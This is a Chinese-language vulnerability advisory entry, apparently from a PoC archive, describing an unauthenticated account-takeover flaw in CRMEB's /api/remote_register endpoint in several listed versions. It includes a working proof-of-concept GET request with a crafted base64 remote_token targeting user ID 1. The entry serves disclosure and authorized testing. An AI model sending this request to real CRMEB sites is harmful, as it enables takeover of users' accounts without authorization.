---
title: CRMEB /api/remote_register 权限绕过漏洞
cve: ''
severity: 严重
type: 权限绕过
vendor: crmeb
product: ''
published: '2026-09-29'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/lMpDDTT_Rn-uzBI9S1DwBivNihFGMrBFlWzQ0YYpODPHlLqI3REWgzPQEEGVA3O5DFQENwYp3UYr0skCFK5K7ILz9PBkc4Ly
references:
- https://gobysec.net/updates#
---

# CRMEB /api/remote_register 权限绕过漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lMpDDTT_Rn-uzBI9S1DwBivNihFGMrBFlWzQ0YYpODPHlLqI3REWgzPQEEGVA3O5DFQENwYp3UYr0skCFK5K7ILz9PBkc4Ly) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：权限绕过
- **收录日期**：2026-09-29
- **PoC 状态**：Public

## 描述

CRMEB 是一套基于 PHP 的开源电商零售分销管理系统，提供商城、分销、多商户等零售电商能力，广泛应用于电商零售场景。其 /api/remote_register 登录注册接口存在未授权访问缺陷，攻击者无需有效凭据即可调用该接口，在已知用户标识存在时修改其积分信息并获取可用的会话令牌，实现对目标账号的越权接管。漏洞影响 v5.4.0、v5.6.1、v5.6.3.1、v6.0.0 等版本，PoC/EXP 与在野利用均已公开。

## PoC

```http
GET /api/remote_register?remote_token=eyJ1aWQiOjEsInBob25lIjoiIiwibmlja25hbWUiOiJ6enFheCIsImF2YXRhciI6IiIsIm5vd19tb25leSI6MCwiaW50ZWdyYWwiOjAsImV4cCI6MH0= HTTP/1.1
Host:
```

独立文件：[`pocs/2026/2026_crmeb-api-remote-register-权限绕过漏洞.http`](../../pocs/2026/2026_crmeb-api-remote-register-权限绕过漏洞.http)


## 参考链接

- https://gobysec.net/updates#
